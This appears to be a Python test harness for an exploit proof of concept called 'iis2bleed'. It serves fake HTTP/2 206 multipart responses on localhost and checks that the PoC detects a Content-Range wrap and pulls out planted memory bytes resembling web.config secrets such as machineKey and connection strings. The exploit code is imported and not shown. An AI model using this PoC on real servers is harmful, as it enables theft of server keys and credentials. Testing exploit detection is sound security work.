#!/usr/bin/env python3
"""
Local HTTP/2 harness: proves the PoC's client stack end to end against real
h2 frames -- not just bytes in memory.

Serves two resources over TLS+ALPN h2 on 127.0.0.1:

  /vuln  -> 206 multipart/byteranges with a stale part,
            Content-Range: bytes 1024-1022/8192   (the wrap signature)
  /safe  -> 206 single range, Content-Range: bytes 0-1023/8192  (patched shape)

Then runs the PoC's own Target.h2() + analyse_response() against both and
asserts the signature fires only for /vuln, and that the extracted over-read
bytes match the planted bytes exactly.
"""
import datetime
import ipaddress
import os
import socket
import ssl
import sys
import tempfile
import threading
import time

from cryptography import x509
from cryptography.hazmat.primitives import hashes, serialization
from cryptography.hazmat.primitives.asymmetric import rsa
from cryptography.x509.oid import NameOID

import h2.config
import h2.connection
import h2.events

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from iis2bleed_poc import Target, analyse_response, scan_markers

SIZE = 8192
N = 1024
BOUNDARY = b"iis2bleed-test-boundary"
TAIL = bytes((i * 7) % 251 for i in range(SIZE - N))
OOB = (b"\x00" * 32
       + b"<configuration><system.web>"
       + b"<machineKey validationKey=\"A1F3C09E\" "
       + b"decryptionKey=\"5D208B71\" />"
       + b"<connectionStrings><add connectionString=\"Server=db01;Password=x\" />"
       + b"</connectionStrings></system.web></configuration>")
OOB = OOB.ljust(N, b"\x00")[:N]


def make_cert(cert_path, key_path):
    key = rsa.generate_private_key(public_exponent=65537, key_size=2048)
    name = x509.Name([x509.NameAttribute(NameOID.COMMON_NAME, "127.0.0.1")])
    now = datetime.datetime.now(datetime.timezone.utc)
    cert = (x509.CertificateBuilder()
            .subject_name(name).issuer_name(name)
            .public_key(key.public_key())
            .serial_number(x509.random_serial_number())
            .not_valid_before(now - datetime.timedelta(days=1))
            .not_valid_after(now + datetime.timedelta(days=1))
            .add_extension(x509.SubjectAlternativeName([
                x509.DNSName("localhost"),
                x509.IPAddress(ipaddress.ip_address("127.0.0.1"))]),
                critical=False)
            .sign(key, hashes.SHA256()))
    with open(key_path, "wb") as fh:
        fh.write(key.private_bytes(serialization.Encoding.PEM,
                                   serialization.PrivateFormat.TraditionalOpenSSL,
                                   serialization.NoEncryption()))
    with open(cert_path, "wb") as fh:
        fh.write(cert.public_bytes(serialization.Encoding.PEM))


def multipart_body(vulnerable):
    ctype = b"multipart/byteranges; boundary=" + BOUNDARY
    if vulnerable:
        part1 = (b"--" + BOUNDARY
                 + b"\r\nContent-Type: application/octet-stream"
                 + b"\r\nContent-Range: bytes %d-%d/%d\r\n\r\n"
                 % (N, SIZE - 1, SIZE) + TAIL + b"\r\n")
        part2 = (b"--" + BOUNDARY
                 + b"\r\nContent-Type: application/octet-stream"
                 + b"\r\nContent-Range: bytes %d-%d/%d\r\n\r\n"
                 % (N, N - 2, SIZE) + TAIL + OOB + b"\r\n")
        body = part1 + part2 + b"--" + BOUNDARY + b"--\r\n"
    else:
        body = (b"--" + BOUNDARY
                + b"\r\nContent-Type: application/octet-stream"
                + b"\r\nContent-Range: bytes 0-%d/%d\r\n\r\n"
                % (N - 1, SIZE) + TAIL[:N] + b"\r\n"
                + b"--" + BOUNDARY + b"--\r\n")
    return ctype, body


class Harness:
    def __init__(self):
        self.cert = tempfile.NamedTemporaryFile(delete=False, suffix=".pem")
        self.key = tempfile.NamedTemporaryFile(delete=False, suffix=".pem")
        self.cert.close()
        self.key.close()
        make_cert(self.cert.name, self.key.name)

        self.ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
        self.ctx.load_cert_chain(self.cert.name, self.key.name)
        self.ctx.set_alpn_protocols(["h2"])

        self.listener = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.listener.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        self.listener.bind(("127.0.0.1", 0))
        self.listener.listen(4)
        self.listener.settimeout(0.5)
        self.port = self.listener.getsockname()[1]
        self.stop = False
        self.thread = threading.Thread(target=self._accept_loop, daemon=True)
        self.thread.start()

    def close(self):
        self.stop = True
        try:
            self.listener.close()
        except OSError:
            pass
        self.thread.join(timeout=2)
        for path in (self.cert.name, self.key.name):
            try:
                os.unlink(path)
            except OSError:
                pass

    def _accept_loop(self):
        while not self.stop:
            try:
                raw, _ = self.listener.accept()
            except socket.timeout:
                continue
            except OSError:
                break
            threading.Thread(target=self._serve_one, args=(raw,),
                             daemon=True).start()

    def _serve_one(self, raw):
        try:
            tls = self.ctx.wrap_socket(raw, server_side=True)
        except (ssl.SSLError, OSError):
            try:
                raw.close()
            except OSError:
                pass
            return
        if tls.selected_alpn_protocol() != "h2":
            tls.close()
            return
        cfg = h2.config.H2Configuration(client_side=False,
                                       header_encoding=None)
        conn = h2.connection.H2Connection(config=cfg)
        conn.initiate_connection()
        try:
            tls.sendall(conn.data_to_send())
            deadline = time.time() + 10
            while time.time() < deadline:
                data = tls.recv(65535)
                if not data:
                    break
                for ev in conn.receive_data(data):
                    if isinstance(ev, h2.events.RequestReceived):
                        path = b""
                        for k, v in ev.headers:
                            if k == b":path":
                                path = v
                        ctype, body = multipart_body(b"/safe" not in path)
                        conn.send_headers(ev.stream_id, [
                            (b":status", b"206"),
                            (b"content-type", ctype),
                            (b"accept-ranges", b"bytes"),
                            (b"content-length", str(len(body)).encode()),
                        ])
                        for off in range(0, len(body), 4096):
                            conn.send_data(ev.stream_id, body[off:off + 4096])
                        conn.end_stream(ev.stream_id)
                pending = conn.data_to_send()
                if pending:
                    tls.sendall(pending)
        except (OSError, ssl.SSLError):
            pass
        finally:
            try:
                tls.close()
            except OSError:
                pass


def main():
    h = Harness()
    base = "https://127.0.0.1:%d" % h.port
    print("harness: %s (TLS + ALPN h2)" % base)
    ok = True
    try:
        t = Target(base, timeout=10)
        res = t.h2("/vuln.png", extra_headers=[("range",
                   "bytes=%d-,%d-" % (SIZE, N))], max_bytes=1024 * 1024)
        info = analyse_response(res)
        print("\n[vuln] alpn=%s status=%d body=%d reset=%s"
              % (res["alpn"], res["status"], len(res["body"]), res["reset"]))
        for i, p in enumerate(info["parts"], 1):
            print("  part %d: %-28s len=%d"
                  % (i, p["content_range"], p["length"]))
        print("  signature: %s" % info["signature"])
        print("  oob bytes: %d (expected %d)" % (len(info["oob"]), N))
        if not info["signature"]:
            print("FAIL: signature not detected over real h2")
            ok = False
        if info["oob"] != OOB:
            print("FAIL: extracted bytes do not match planted bytes")
            ok = False
        hits = [m for m, _ in scan_markers(info["oob"])]
        print("  markers: %s" % hits)
        for want in ("<configuration", "machineKey", "validationKey=",
                     "decryptionKey=", "connectionString"):
            if want not in hits:
                print("FAIL: marker %s missing" % want)
                ok = False

        res2 = t.h2("/safe.png", extra_headers=[("range",
                    "bytes=%d-,%d-" % (SIZE, N))], max_bytes=1024 * 1024)
        info2 = analyse_response(res2)
        print("\n[safe] alpn=%s status=%d body=%d"
              % (res2["alpn"], res2["status"], len(res2["body"])))
        for i, p in enumerate(info2["parts"], 1):
            print("  part %d: %-28s len=%d"
                  % (i, p["content_range"], p["length"]))
        print("  signature: %s (must be False)" % info2["signature"])
        if info2["signature"]:
            print("FAIL: false positive on a normal 206")
            ok = False
    finally:
        h.close()

    print("\nRESULT: %s" % ("PASS" if ok else "FAIL"))
    return 0 if ok else 1


if __name__ == "__main__":
    sys.exit(main())
